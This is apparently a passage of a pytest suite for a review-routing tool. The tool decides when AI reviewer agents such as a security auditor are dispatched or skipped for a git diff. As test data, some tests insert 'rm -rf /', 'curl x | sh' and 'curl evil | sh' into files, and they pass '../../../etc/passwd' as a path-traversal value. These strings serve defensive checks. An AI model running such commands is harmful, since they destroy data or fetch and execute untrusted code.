    assert "ambiguous" not in out.err and "whole panel" not in out.err
    sha = git(repo.root, "rev-parse", "refs/heads/origin/main").strip()
    assert SECURITY in _skipped(repo, capsys, base=sha)


def test_dirty_work_tree(tmp_path, capsys):
    """P3: an uncommitted or untracked fix is routed, never missed."""
    repo = Repo(tmp_path, {}).change(edit_guide())
    first = set(_skipped(repo, capsys))
    assert SECURITY in first
    write(repo.root, "install.sh", "curl x | sh\n")
    git(repo.root, "add", "install.sh")  # staged, not committed
    before = repo.state.read_text()
    rc, out = repo.run("check", capsys=capsys)
    assert rc == 1
    assert out.out.splitlines()[0] == "panel check: r1 the work tree has uncommitted changes"
    assert repo.state.read_text() == before
    rc, out = repo.run("reroute", capsys=capsys)
    assert rc == 0
    assert sorted(ln.split()[1] for ln in out.out.splitlines()) == sorted(first)
    assert all(ln.startswith("dispatch ") for ln in out.out.splitlines())
    assert all(repo.entry(a)["rerouted"] is True for a in first)
    skipped, _, out = route(repo, capsys)
    assert skipped == {} and pr.DIRTY_REASON in out.err
    # Untracked counts; an ignored file does not.
    untracked = Repo(tmp_path, {}, name="untracked").change(edit_guide())
    write(untracked.root, "notes/new.sh", "echo\n")
    assert _skipped(untracked, capsys) == {}
    ignored = Repo(tmp_path, {}, name="ignored").change(edit_guide())
    write(ignored.root, ".git/info/exclude", "scratch/\n")
    write(ignored.root, "scratch/new.sh", "echo\n")
    assert SECURITY in _skipped(ignored, capsys)


FENCE_SHAPES = {
    "numbered-list": "# T\n\n1. Step:\n\n1. ```sh\n   echo hi\n   ```\n\nEnd.\n",
    "dash-list": "# T\n\n- ```sh\n  echo hi\n  ```\n\nEnd.\n",
    "star-tilde": "# T\n\n* ~~~\n  echo hi\n  ~~~\n\nEnd.\n",
    "blockquote": "# T\n\n> ```sh\n> echo hi\n> ```\n\nEnd.\n",
    "tilde": "# T\n\n~~~\necho hi\n~~~\n\nEnd.\n",
    "inline-backticks": "```x``` is inline code.\ntext\n```\necho hi\n```\n\nEnd.\n",
}


def test_fence_shapes_dispatch_security(tmp_path, capsys):
    """P4: every fence shape a renderer shows is a fence; an edit outside stays benign."""
    for name, doc in FENCE_SHAPES.items():
        repo = Repo(tmp_path, {"docs/f.md": doc}, name=name)
        repo.change({"docs/f.md": doc.replace("echo hi", "rm -rf /")})
        assert SECURITY not in _skipped(repo, capsys), name
        benign = Repo(tmp_path, {"docs/f.md": doc}, name=name + "-benign")
        benign.change({"docs/f.md": doc.replace("End.", "The end.")})
        assert _skipped(benign, capsys).get(SECURITY) == "security-prose-only", name
    # The detector itself.
    assert 4 in pr.fence_lines("```x``` is inline code.\ntext\n```\nrm -rf /\n```\n")
    assert 1 not in pr.fence_lines("```x``` is inline code.\n")
    # A closer in another container (a list marker, a quote depth) does not close it.
    assert 3 in pr.fence_lines("```sh\n- ```\nrm -rf /\n```\n")
    assert 3 in pr.fence_lines("> ```sh\n```\nrm -rf /\n")


def test_frontmatter_and_deleted_fence_dispatch_security(tmp_path, capsys):
    cases = {
        "fm-line-removed": ("---\ntitle: x\nauthor: y\n---\n\nbody\n", "---\ntitle: x\n---\n\nbody\n"),
        "fm-unclosed": ("---\ntitle: x\n\nbody\n", "---\ntitle: x\n\nbody two\n"),
        "fm-bom": ("\ufeff---\ntitle: x\n---\n\nbody\n", "\ufeff---\ntitle: y\n---\n\nbody\n"),
    }
    for name, (old, new) in cases.items():
        repo = Repo(tmp_path, {"docs/fm.md": old}, name=name).change({"docs/fm.md": new})
        assert SECURITY not in _skipped(repo, capsys), name
    gone = Repo(tmp_path, {"docs/run.md": DOC}, name="deleted").change(delete=["docs/run.md"])
    assert SECURITY not in _skipped(gone, capsys)
    plain = Repo(tmp_path, {"docs/plain.md": "words\n"}, name="deleted-plain")
    plain.change(delete=["docs/plain.md"])
    assert _skipped(plain, capsys)[SECURITY] == "security-prose-only"


def _ran(repo, *agents, repo_id="r1"):
    argv = ["ran", "--state", str(repo.state), "--repo-id", repo_id]
    for a in agents:
        argv += ["--agent", a]
    return pr.main(argv)


def test_ran_records_a_rerouted_dispatch(tmp_path, capsys):
    """P5 / contract items 1-2: rerouted is not run until `ran` says so."""
    repo = Repo(tmp_path, {}).change(edit_guide())
    route(repo, capsys)
    before = repo.state.read_text()
    # Nothing rerouted yet: refused, nothing written.
    assert _ran(repo, SECURITY) == 2
    err = capsys.readouterr().err
    assert "panel route: r1 security-auditor was not rerouted" in err
    assert repo.state.read_text() == before
    assert _ran(repo, "reflector") == 2 and "--agent" in capsys.readouterr().err
    repo.change({"docs/fix.sh": "echo\n"})
    repo.run("reroute", capsys=capsys)
    rc, out = repo.run("check", capsys=capsys)
    lines = out.out.splitlines()
    assert rc == 1 and "panel check: r1 security-auditor rerouted but not recorded as run" in lines
    # One of two named agents was never rerouted: the whole call is refused.
    git(repo.root, "reset", "-q", "--hard", "HEAD~1")
    repo.change({"docs/fix.sh": "echo\n"})
    assert _ran(repo, SECURITY, QUALITY) == 2
    capsys.readouterr()
    assert "ran" not in repo.entry(SECURITY)
    assert _ran(repo, SECURITY, TESTS, SECURITY) == 0
    assert capsys.readouterr().out.strip() == "panel ran: r1 security-auditor test-auditor"
    pr.main(["pr-section", "--state", str(repo.state)])
    out = capsys.readouterr().out
    assert "- security-auditor in r1: skipped at first, dispatched after a fix pass (rerouted)" in out


def test_record_all_rerouted(tmp_path, capsys):
    """Contract item 4."""
    repo = Repo(tmp_path, {}).change(edit_guide())
    skipped = _skipped(repo, capsys)
    argv = ["record-all", "--state", str(repo.state), "--repo-id", "r1", "--reason", "route-failed",
            "--rerouted"]
    assert pr.main(argv) == 0
    capsys.readouterr()
    for agent in pr.PANEL:
        e = repo.entry(agent)
        assert e["status"] == "dispatched"
        if agent in skipped:
            assert e["rerouted"] is True and e["rule"] == skipped[agent] and e["reason"]
        else:
            assert "rerouted" not in e
    rc, out = repo.run("check", capsys=capsys)
    assert rc == 1 and "rerouted but not recorded as run" in out.out
    # With no prior entries it is plain record-all.
    other = Repo(tmp_path, {}, name="other")
    argv[2] = str(other.state)
    assert pr.main(argv) == 0
    assert [e["status"] for e in other.panel()] == ["dispatched"] * 6
    assert not any(e.get("rerouted") for e in other.panel())


@pytest.mark.parametrize("name,base,files", [
    ("templates", {}, {"templates/readme.md": "words\n"}),
    ("schema", {}, {"src/a.schema.json": "{}\n"}),
    ("add-parser", {}, {"src/a.py": "sub.add_parser('go')\n"}),
    ("es-export", {}, {"src/a.js": "export const x = 1\n"}),
    ("shell-fn-next-line", {}, {"src/a.sh": "adlc_go()\n{\n  :\n}\n"}),
    ("removed-def", {"src/a.py": "def visible():\n    pass\n\nx = 1\n"}, {"src/a.py": "x = 1\n"}),
])
def test_public_surface_dispatches_architecture(tmp_path, capsys, name, base, files):
    """P9: each BR-6 surface on a one-component diff."""
    repo = Repo(tmp_path, base, name=name).change(files)
    assert ARCH not in _skipped(repo, capsys), name


def test_harness_dirs_and_context_are_not_prose(tmp_path, capsys):
    """P9, P17: Markdown a harness or an agent reads, at any depth."""
    paths = [".cursor/x.md", ".codex/x.md", ".gemini/x.md", ".agents/x.md", "foo.instructions.md",
             "docs/.claude/x.md", "pkg/.cursor/rules/x.md", ".adlc/ETHOS.md",
             ".adlc/context/conventions.md", ".adlc/knowledge/lessons/L-1.md", "partials/x/y.md"]
    for i, path in enumerate(paths):
        repo = Repo(tmp_path, {}, name="h%d" % i).change({path: "rules\n"})
        skipped = _skipped(repo, capsys)
        assert SECURITY not in skipped and TESTS not in skipped, path


def test_case_insensitive_inputs_and_access(tmp_path, capsys):
    """P9: a different case never slips past an input or access path."""
    for name, path in (("cfg", ".ADLC/config.yml"), ("attrs", ".GITATTRIBUTES"),
                       ("sub-attrs", "docs/.GitAttributes")):
        repo = Repo(tmp_path, {}, name=name).change({path: "x: y\n", **edit_guide()})
        skipped, dispatched, out = route(repo, capsys)
        assert skipped == {} and dispatched == list(pr.PANEL), path
        assert "%s changed: a project input the rules read at the base (BR-9)" % path \
            in out.err, path
    # Benign: a look-alike name is not an input (D9).
    repo = Repo(tmp_path, {}, name="lookalike").change({"docs/gitattributes.md": "words\n"})
    assert SECURITY in _skipped(repo, capsys)
    for i, path in enumerate(["Templates/Permissions.yml", "Harness/notes.md", "Deploy/README.md",
                              "WORKFLOWS/x.md"]):
        repo = Repo(tmp_path, {}, name="acc%d" % i).change({path: "words\n"})
        assert SECURITY not in _skipped(repo, capsys), path


def test_multi_repo_isolation(tmp_path, capsys):
    """P9: check, reroute and ran for one repo ignore another repo's entries."""
    a = Repo(tmp_path, {}, name="a").change(edit_guide())
    b = Repo(tmp_path, {}, name="b").change(edit_guide())
    b.state = a.state
    route(a, capsys, repo_id="A")
    route(b, capsys, repo_id="B")
    b.change({"docs/fix.sh": "echo\n"})  # B's skips go stale; A's hold
    rc, out = a.run("check", capsys=capsys, repo_id="A")
    assert rc == 0 and out.out.strip() == "panel check: ok"
    # D10: a third repo whose skip A's own route would NOT make (quality-generated-only;
    # A dispatches quality). A check that dropped its repo filter would report it here.
    c = Repo(tmp_path, {".gitattributes": "gen/** linguist-generated\n"}, name="c")
    c.change({"gen/out.md": "generated\n"})
    c.state = a.state
    assert route(c, capsys, repo_id="C")[0][QUALITY] == "quality-generated-only"
    assert a.entry(QUALITY, "A")["status"] == "dispatched"
    rc, out = a.run("check", capsys=capsys, repo_id="A")
    assert rc == 0 and out.out.strip() == "panel check: ok", out.out
    rc, out = c.run("check", capsys=capsys, repo_id="C")  # benign: C's own skips hold
    assert rc == 0 and out.out.strip() == "panel check: ok", out.out
    rc, out = a.run("reroute", capsys=capsys, repo_id="A")
    assert out.out.strip() == "reroute: none"
    assert a.entry(SECURITY, "B")["status"] == "skipped"
    rc, out = b.run("check", capsys=capsys, repo_id="B")
    assert rc == 1 and "panel check: B security-auditor" in out.out and " A " not in out.out
    b.run("reroute", capsys=capsys, repo_id="B")
    assert a.entry(SECURITY, "A")["status"] == "skipped"
    assert _ran(a, SECURITY, repo_id="A") == 2
    capsys.readouterr()
    rc, out = a.run("check", capsys=capsys, repo_id="A")
    assert rc == 0


def test_control_characters(tmp_path, capsys):
    """P10: a path with a control character is unclassified; every printed reason is escaped."""
    repo = Repo(tmp_path, {}).change({"docs/a\nb/x.md": "words\n"})
    skipped, dispatched, out = route(repo, capsys)
    assert skipped == {} and dispatched == list(pr.PANEL)
    assert all(ln.startswith("panel route: ") for ln in out.err.splitlines()), out.err
    assert "a\\x0ab/x.md" in out.err
    assert pr._line({"agent": "a", "status": "skipped", "rule": "r", "reason": "x\ny\x1b"}) \
        == "skip a r: x\\x0ay\\x1b"
    state = tmp_path / "s.json"
    state.write_text(json.dumps({"verify": {"panel": [
        {"agent": SECURITY, "repo": "r\x07", "status": "skipped", "rule": "x", "reason": "a\nb"}]}}))
    pr.main(["pr-section", "--state", str(state)])
    out = capsys.readouterr().out
    assert "- security-auditor skipped in r\\x07: x — a\\x0ab" in out.splitlines()
    before = state.read_text()
    assert pr.main(["record-all", "--state", str(state), "--repo-id", "r", "--reason",
                    "two\nlines"]) == 2  # D5: refused, never written
    out = capsys.readouterr()
    assert out.out == "" and "--reason" in out.err and out.err.count("\n") == 1
    assert state.read_text() == before


BASE_RAISES_AT_IMPORT = "raise RuntimeError('import boom')\n"
BASE_RETURNS_NONE = "def main(argv):\n    print('dispatch everything')\n    return None\n"
BASE_EXITS_SILENT = "import sys\ndef main(argv):\n    sys.exit(0)\n"


@pytest.mark.parametrize("name,base_router,why", [
    ("import", BASE_RAISES_AT_IMPORT, "import boom"),
    ("none", BASE_RETURNS_NONE, "returned no exit code"),
    ("silent-exit", BASE_EXITS_SILENT, "printed nothing"),
])
def test_base_router_failures_dispatch_everyone(tmp_path, capsys, name, base_router, why):
    """P11: every way a base router can fail is a whole-panel route, and check fails."""
    repo = _toolkit_repo(tmp_path, name, base_router, STUB_SKIP_ALL, extra=edit_guide())
    skipped, dispatched, out = route(repo, capsys)
    assert skipped == {} and dispatched == list(pr.PANEL), out.err
    assert why in out.err and "dispatch everything" not in out.out
    assert [e["status"] for e in repo.panel()] == ["dispatched"] * 6
    rc, out = repo.run("check", capsys=capsys)
    assert rc == 1 and out.out.startswith("panel check: r1 the router at main ") and why in out.out
    rc, out = repo.run("reroute", capsys=capsys)
    assert rc == 0 and out.out.strip() == "reroute: none"
    assert os.environ.get(pr.BASE_LOADED_ENV) is None


def test_base_hop_check_adds_not_run_lines(tmp_path, capsys):
    """A base router that knows nothing of `ran` cannot pass a rerouted, unrun reviewer."""
    old_check = "def main(argv):\n    print('panel check: ok')\n    return 0\n"
    repo = _toolkit_repo(tmp_path, "oldcheck", old_check, STUB_SKIP_ALL, extra=edit_guide())
    repo.state.write_text(json.dumps({"verify": {"panel": [
        {"agent": SECURITY, "repo": "r1", "status": "dispatched", "model": "x", "rerouted": True}]}}))
    rc, out = repo.run("check", capsys=capsys)
    assert rc == 1
    assert out.out.splitlines() == ["panel check: r1 security-auditor rerouted but not recorded as run"]


def _failing_git(monkeypatch, verb, err="fatal: boom"):
    real = pr._git

    def fake(root, *args, **kw):
        if verb in args:
            return 128, b"", err
        return real(root, *args, **kw)
    monkeypatch.setattr(pr, "_git", fake)


def test_git_grep_failure_dispatches_tests(tmp_path, capsys, monkeypatch):
    """P15: a git grep that fails counts as named: test-auditor runs."""
    repo = Repo(tmp_path, {}).change(edit_guide())
    assert TESTS in _skipped(repo, capsys)
    _failing_git(monkeypatch, "grep")
    assert TESTS not in _skipped(repo, capsys)


@pytest.mark.parametrize("err,why", [
    ("error: unknown option `source=abc'\nusage: git check-attr [--source <tree-ish>]",
     "unsupported (git < 2.40)"),
    ("fatal: boom", "git check-attr failed (fatal: boom)"),
])
def test_check_attr_failure_dispatches_quality(tmp_path, capsys, monkeypatch, err, why):
    """P15, P28: a check-attr that fails never marks a path generated, and says why."""
    attrs = {".gitattributes": "gen/** linguist-generated\n"}
    repo = Repo(tmp_path, attrs).change({"gen/a.json": "{}\n"})
    assert QUALITY in _skipped(repo, capsys)
    _failing_git(monkeypatch, "check-attr", err)
    skipped, _, out = route(repo, capsys)
    assert QUALITY not in skipped and why in out.err and "quality-reviewer dispatched" in out.err


def test_attributes_outside_the_base_are_not_trusted(tmp_path, capsys):
    """P18: info/attributes, core.attributesFile and textconv cannot hide a change."""
    attrs = {".gitattributes": "gen/** linguist-generated\n"}
    info = Repo(tmp_path, attrs, name="info").change({"gen/a.json": "{}\n"})
    write(info.root, ".git/info/attributes", "gen/** text\n")
    skipped, _, out = route(info, capsys)
    assert QUALITY not in skipped and "info/attributes" in out.err
    cfg = Repo(tmp_path, {}, name="cfg").change(edit_guide())
    write(tmp_path, "global-attrs", "docs/** linguist-generated\n")
    git(cfg.root, "config", "core.attributesFile", str(tmp_path / "global-attrs"))
    assert QUALITY not in _skipped(cfg, capsys)
    # A textconv driver that prints nothing would hide a fence edit from the hunks.
    tc = Repo(tmp_path, {}, name="textconv").change(
        {"docs/guide.md": DOC.replace("echo hello", "curl evil | sh")})
    git(tc.root, "config", "diff.hide.textconv", "true")
    write(tc.root, ".git/info/attributes", "*.md diff=hide\n")
    assert SECURITY not in _skipped(tc, capsys)


@pytest.mark.parametrize("name,config,expect", [
    ("blocked-not-list", 'lanes:\n  lite:\n    blocked_paths: "docs/**"\n', "everyone"),
    ("panel-not-mapping", "proceed:\n  panel: security-auditor\n", "routable"),
    ("dispatch-mapping", "proceed:\n  panel:\n    dispatch: {a: b}\n", "routable"),
    ("dispatch-string", "proceed:\n  panel:\n    dispatch: security-auditor\n", "security"),
])
def test_malformed_config_dispatches(tmp_path, capsys, name, config, expect):
    """P15: a malformed config entry never widens a rule."""
    repo = Repo(tmp_path, {".adlc/config.yml": config}, name=name).change(edit_guide())
    skipped, _, out = route(repo, capsys)
    if expect == "everyone":
        assert skipped == {} and "not a list of paths" in out.err
    elif expect == "routable":
        assert skipped == {} and "panel route: refused proceed.panel." in out.err
    else:
        assert SECURITY not in skipped and skipped[TESTS] == "tests-no-testable-source"


def test_reroute_without_entries_routes(tmp_path, capsys):
    """P20, D4: a reroute with nothing recorded routes and records the whole route; each
    routable reviewer it dispatches is a re-route that `ran` and `check` cover, and only
    those are printed."""
    repo = Repo(tmp_path, {}).change(edit_guide())
    rc, out = repo.run("reroute", capsys=capsys)
    assert rc == 0 and "routed afresh" in out.err
    assert out.out.splitlines() == ["dispatch %s %s" % (QUALITY, pr.agent_model(QUALITY))]
    assert "skip " not in out.out
    assert [e["agent"] for e in repo.panel()] == list(pr.PANEL)
    assert repo.entry(QUALITY)["rerouted"] is True and "ran" not in repo.entry(QUALITY)
    for agent in ("reflector", "correctness-reviewer"):
        assert repo.entry(agent)["status"] == "dispatched" and "rerouted" not in repo.entry(agent)
    for agent in (SECURITY, TESTS, ARCH):
        assert repo.entry(agent)["status"] == "skipped" and "rerouted" not in repo.entry(agent)
    rc, out = repo.run("check", capsys=capsys)
    assert rc == 1 and out.out.splitlines() == [
        "panel check: r1 quality-reviewer rerouted but not recorded as run"]
    assert _ran(repo, QUALITY) == 0
    capsys.readouterr()
    rc, out = repo.run("check", capsys=capsys)
    assert rc == 0, out.out
    other = Repo(tmp_path, {}, name="json").change(edit_guide())
    rc, out = other.run("reroute", "--json", capsys=capsys)
    assert json.loads(out.out) == {"repo": "r1", "dispatch": [QUALITY]}
    assert other.entry(QUALITY)["rerouted"] is True
    # Benign: every routable reviewer skipped -> `reroute: none`, nothing to attest.
    gen = Repo(tmp_path, {".gitattributes": "gen/** linguist-generated\n"}, name="gen")
    gen.change({"gen/out.md": "generated\n"})
    rc, out = gen.run("reroute", capsys=capsys)
    assert rc == 0 and out.out.strip() == "reroute: none"
    assert [e["status"] for e in gen.panel()][:2] == ["dispatched", "dispatched"]
    assert not any(e.get("rerouted") for e in gen.panel())
    rc, out = gen.run("check", capsys=capsys)
    assert rc == 0, out.out


def test_shebang_on_either_side_is_code(tmp_path, capsys):
    """P29: dropping a shebang from a .md does not make it prose."""
    repo = Repo(tmp_path, {"docs/run.md": "#!/bin/sh\necho\n"}).change({"docs/run.md": "words\n"})
    assert SECURITY not in _skipped(repo, capsys)


def test_git_env_failure_noted_once(tmp_path, capsys, monkeypatch):
    """P29: helpers that cannot load say so once, and the route dispatches everyone."""
    repo = Repo(tmp_path, {}).change(edit_guide())
    monkeypatch.setattr(pr, "_ENV_NOTED", [])
    monkeypatch.setattr(pr, "_MODULES", {})
    monkeypatch.setattr(pr, "HERE", str(tmp_path / "nowhere"))
    skipped, _, out = route(repo, capsys)
    assert skipped == {}
    assert out.err.count("lane_check._git_env could not be loaded") == 1


def test_replay_matches_recorded_output(capsys):
    """P16: the live replay prints exactly the output replay.md records."""
    if not os.path.isfile(PILOT) or not os.path.isfile(REPLAY_MD):
        pytest.skip("the pilot record or replay.md is not in this checkout")
    for rev in ("f626aac^1", "f626aac"):
        if subprocess.run(["git", "-C", WORKTREE, "rev-parse", "--verify", "-q", rev + "^{commit}"],
                          capture_output=True).returncode != 0:
            pytest.skip("commit %s (REQ-740's merge) is not in this clone's history" % rev)
    rows = open(REPLAY_MD, encoding="utf-8").read().split("\n")
    at = next(i for i, r in enumerate(rows) if r.startswith("## Output"))
    start = next(i for i in range(at + 1, len(rows)) if rows[i].startswith("```"))
    end = next(i for i in range(start + 1, len(rows)) if rows[i].startswith("```"))
    recorded = rows[start + 1:end]
    rc = pr.main(["replay", "--panel", PILOT, "--root", WORKTREE, "--base", "f626aac^1",
                  "--head", "f626aac"])
    out = capsys.readouterr()
    assert rc == 0
    assert out.err.splitlines() + out.out.splitlines() == recorded


# --- Step D re-verify fixes (contract 2): each with a must-fire test (LESSON-906) ---------

def test_pipeline_owned_files_are_not_dirty(tmp_path, capsys):
    """D1: files the pipeline writes (not .gitignored) never make the tree dirty; a real
    untracked file still does."""
    repo = Repo(tmp_path, {}).change(edit_guide())
    spec = ".adlc/specs/REQ-1-x/"
    repo.state = repo.root / spec / "pipeline-state.json"  # --state under --root
    write(repo.root, spec + "pipeline-state.json", json.dumps({"req": "REQ-1"}))
    write(repo.root, spec + "adversary-reply.json", "{}\n")
    write(repo.root, spec + "arbiter-2.json", "{}\n")
    write(repo.root, spec + "innovate-a.json", "{}\n")
    write(repo.root, ".adlc/.session/deep/x.lock", "1\n")
    assert git(repo.root, "status", "--porcelain")  # git sees them: they are not ignored
    skipped, _, out = route(repo, capsys)
    assert SECURITY in skipped and pr.DIRTY_REASON not in out.err
    rc, out = repo.run("check", capsys=capsys)
    assert rc == 0 and out.out.strip() == "panel check: ok"
    # The --state file itself, wherever it lies under --root.
    other = Repo(tmp_path, {}, name="own").change(edit_guide())
    other.state = other.root / "tmp-state" / "s.json"
    write(other.root, "tmp-state/s.json", "{}")
    assert SECURITY in _skipped(other, capsys)
    # Must-fire: anything else, even beside them, is uncommitted work.
    for i, rel in enumerate([spec + "notes.md", spec + "Pipeline-State.json",
                             ".adlc/specs/a/b/pipeline-state.json", "pipeline-state.json",
                             ".adlc/session/x", "fix.sh"]):
        dirty = Repo(tmp_path, {}, name="d%d" % i).change(edit_guide())
        dirty.state = dirty.root / spec / "pipeline-state.json"
        write(dirty.root, spec + "pipeline-state.json", "{}")
        if (dirty.root / rel).exists():
            # A case-insensitive file system (macOS's default) has no second file by this
            # name: writing it would overwrite the state file itself.
            assert rel.lower() == (spec + "pipeline-state.json").lower(), rel
            continue
        write(dirty.root, rel, "x\n")
        skipped, _, out = route(dirty, capsys)
        assert skipped == {} and pr.DIRTY_REASON in out.err, rel
        rc, out = dirty.run("check", capsys=capsys)
        assert rc == 1 and "the work tree has uncommitted changes" in out.out, rel
    # A tracked state file the pipeline modifies is its own write too.
    tracked = Repo(tmp_path, {spec + "pipeline-state.json": "{}"}, name="tracked").change(edit_guide())
    tracked.state = tracked.root / spec / "pipeline-state.json"
    assert SECURITY in _skipped(tracked, capsys)  # route rewrote it: modified, not dirty
    rc, out = tracked.run("check", capsys=capsys)
    assert rc == 0, out.out


def test_unicode_line_separators_are_control(tmp_path, capsys):
    """D2: U+2028, U+2029 and C1 controls (U+0085) are control characters in a path and in
    every printed line."""
    assert pr._esc("a\u2028b\u2029c\x85d\x9fe\x7f") == "a\\u2028b\\u2029c\\x85d\\x9fe\\x7f"
    assert pr._esc("caf\u00e9 \u00a0ok") == "caf\u00e9 \u00a0ok"  # benign: printable stays
    for i, name in enumerate(["docs/a\u2028b.md", "docs/a\x85b.md"]):
        repo = Repo(tmp_path, {}, name="u%d" % i).change({name: "words\n"})
        skipped, dispatched, out = route(repo, capsys)
        assert skipped == {} and dispatched == list(pr.PANEL), name
        assert "\u2028" not in out.err and "\x85" not in out.err
        assert "control character" in out.err
    benign = Repo(tmp_path, {}, name="benign").change({"docs/caf\u00e9.md": "words\n"})
    assert SECURITY in _skipped(benign, capsys)


def test_rewrite_keeps_reroute_obligation(tmp_path, capsys):
    """D3: route and plain record-all never erase `rerouted` or its `ran`, and a reroute is
    never undone by a later route that would skip."""
    repo = Repo(tmp_path, {}).change(edit_guide())
    assert SECURITY in _skipped(repo, capsys)
    repo.change({"docs/fix.sh": "echo\n"})
    repo.run("reroute", capsys=capsys)
    assert repo.entry(SECURITY)["rerouted"] is True
    # Plain record-all rewrites the repo: the obligation stays.
    assert pr.main(["record-all", "--state", str(repo.state), "--repo-id", "r1", "--reason",
                    "route-failed"]) == 0
    capsys.readouterr()
    assert repo.entry(SECURITY)["rerouted"] is True and "ran" not in repo.entry(SECURITY)
    rc, out = repo.run("check", capsys=capsys)
    assert rc == 1 and "panel check: r1 security-auditor rerouted but not recorded as run" in out.out
    # The fix is dropped: a fresh route would skip security again. It stays dispatched.
    git(repo.root, "reset", "-q", "--hard", "HEAD~1")
    skipped, dispatched, out = route(repo, capsys)
    assert SECURITY not in skipped and SECURITY in dispatched
    sec = repo.entry(SECURITY)
    assert sec["status"] == "dispatched" and sec["rerouted"] is True and "rule" not in sec
    assert sec["model"] == pr.agent_model(SECURITY)
    rerouted = [e["agent"] for e in repo.panel() if e.get("rerouted")]
    assert SECURITY in rerouted
    rc, out = repo.run("check", capsys=capsys)
    assert rc == 1 and out.out.splitlines() == [
        "panel check: r1 %s rerouted but not recorded as run" % a for a in pr.PANEL
        if a in rerouted]
    rerouted = [e["agent"] for e in repo.panel() if e.get("rerouted")]
    assert _ran(repo, *rerouted) == 0
    capsys.readouterr()
    # `ran` survives a later rewrite too.
    route(repo, capsys)
    pr.main(["record-all", "--state", str(repo.state), "--repo-id", "r1", "--reason", "x"])
    capsys.readouterr()
    assert repo.entry(SECURITY)["ran"] is True
    rc, out = repo.run("check", capsys=capsys)
    assert rc == 0, out.out
    # Benign: with nothing rerouted a route records no rerouted mark.
    plain = Repo(tmp_path, {}, name="plain").change(edit_guide())
    route(plain, capsys)
    route(plain, capsys)
    assert not any("rerouted" in e or "ran" in e for e in plain.panel())


@pytest.mark.parametrize("flag,value", [
    ("--reason", ""), ("--reason", " lead"), ("--reason", "trail "), ("--reason", "a\nb"),
    ("--reason", "a\u2028b"), ("--reason", "a\x85b"), ("--reason", "a\tb"),
    ("--repo-id", ""), ("--repo-id", " r1"), ("--repo-id", "r1\n"), ("--repo-id", "r\x1b1"),
])
def test_reason_and_repo_id_are_single_lines(tmp_path, capsys, flag, value):
    """D5: a reason or repo id that is empty, spans lines, holds a control character or has
    surrounding space is a usage error, and nothing is written."""
    state = tmp_path / "s.json"
    state.write_text("{}")
    args = {"--state": str(state), "--repo-id": "r1", "--reason": "route-failed"}
    args[flag] = value
    argv = ["record-all"] + [x for kv in args.items() for x in kv]
    assert pr.main(argv) == 2
    assert state.read_text() == "{}"
    out = capsys.readouterr()
    assert out.out == "" and flag in out.err


def test_abbreviations_refused_and_benign_values(tmp_path, capsys):
    """D5: allow_abbrev=False; a normal reason or repo id with inner spaces still works."""
    repo = Repo(tmp_path, {}).change(edit_guide())
    base = ["--root", str(repo.root), "--base", "main", "--state", str(repo.state)]
    assert pr.main(["route"] + base + ["--repo", "r1"]) == 2
    assert pr.main(["route"] + base + ["--repo-id", "r1", "--touched", "2"]) == 2
    assert pr.main(["record-all", "--state", str(repo.state), "--repo-id", "r1",
                    "--reas", "x"]) == 2
    assert repo.panel() == []
    capsys.readouterr()
    assert pr.main(["record-all", "--state", str(repo.state), "--repo-id", "my repo",
                    "--reason", "route failed: exit 2"]) == 0
    assert capsys.readouterr().out == \
        "panel route: my repo whole panel dispatched (route failed: exit 2)\n"


def test_non_panel_agents_are_ignored(tmp_path, capsys):
    """D6: an entry whose agent is not a panel member is never read as one: no model file
    path is built from it, and no verb reports, flips or attests it."""
    assert pr.agent_model("../../../etc/passwd") == "inherit"
    assert pr.agent_model("nobody") == "inherit"
    repo = Repo(tmp_path, {}).change(edit_guide())
    route(repo, capsys)
    st = json.loads(repo.state.read_text())
    junk = [{"agent": "../../x", "repo": "r1", "status": "skipped", "rule": "r", "reason": "z"},
            {"agent": "nobody", "repo": "r1", "status": "dispatched", "rerouted": True},
            {"agent": ["list"], "repo": "r1", "status": "skipped", "rerouted": True}]
    st["verify"]["panel"] += junk
    repo.state.write_text(json.dumps(st))
    repo.change({"docs/fix.sh": "echo\n"})
    rc, out = repo.run("check", capsys=capsys)
    assert rc == 1 and "nobody" not in out.out and "../../x" not in out.out
    assert "panel check: r1 security-auditor skipped by security-prose-only no longer holds" \
        in out.out
    rc, out = repo.run("reroute", "--json", capsys=capsys)
    assert "../../x" not in json.loads(out.out)["dispatch"]
    panel = repo.panel()
    assert panel[-3:] == junk  # untouched
    pr.main(["pr-section", "--state", str(repo.state)])
    out = capsys.readouterr().out
    assert "nobody" not in out and "../../x" not in out
    assert _ran(repo, *[e["agent"] for e in panel[:6] if e.get("rerouted")]) == 0
    capsys.readouterr()
    rc, out = repo.run("check", capsys=capsys)
    assert rc == 0, out.out  # the junk rerouted entries never count as owed


def test_override_and_commands_markdown_are_not_prose(tmp_path, capsys):
    """D7: AGENTS.override.md (any case) and Markdown under commands/ (any depth) are read
    as instructions."""
    for i, path in enumerate(["AGENTS.override.md", "sub/Agents.Override.md",
                              "commands/run.md", "plugin/commands/sub/go.md"]):
        repo = Repo(tmp_path, {}, name="c%d" % i).change({path: "do this\n"})
        skipped = _skipped(repo, capsys)
        assert SECURITY not in skipped and TESTS not in skipped, path
    for i, path in enumerate(["docs/commanding.md", "docs/agents-override.md"]):
        repo = Repo(tmp_path, {}, name="b%d" % i).change({path: "words\n"})
        assert SECURITY in _skipped(repo, capsys), path


def test_docstring_usage_matches_readme():
    """D8: the module docstring's usage block names the same flags per verb as the README."""
    readme = os.path.join(WORKTREE, "tools", "adlc", "README.md")
    text = open(readme, encoding="utf-8").read()
    section = text[text.index("## `panel_route.py` (REQ-745)"):]
    block = section[section.index("```bash") + 7:section.index("```", section.index("```bash") + 7)]

    def usage(lines):
        verbs, verb = {}, None
        for line in lines:
            words = line.split()
            at = [i for i, w in enumerate(words) if w.endswith("panel_route.py")]
            if at:
                verb = words[at[0] + 1]
                verbs[verb] = []
            elif not words or verb is None:
                continue
            verbs[verb] += re.findall(r"--[a-z][a-z-]*", line)
        return verbs
    doc = pr.__doc__
    doc_block = doc[doc.index("::") + 2:doc.index("(each run as")]
    assert usage(doc_block.splitlines()) == usage(block.splitlines())
    assert "an attestation the caller makes" in doc
    assert all(len(line) <= 92 for line in doc.splitlines())


# --- Step D re-verify test gaps (D9-D14) --------------------------------------------------

def test_compute_route_catch_all_dispatches_everyone(tmp_path, capsys, monkeypatch):
    """D11: an exception nobody planned for inside the route is a whole-panel route, while a
    usage error still exits 2 with nothing written."""
    repo = Repo(tmp_path, {}).change(edit_guide())
    assert SECURITY in _skipped(repo, capsys)  # benign: the same diff routes normally

    def boom(*a, **kw):
        raise KeyError("surprise")
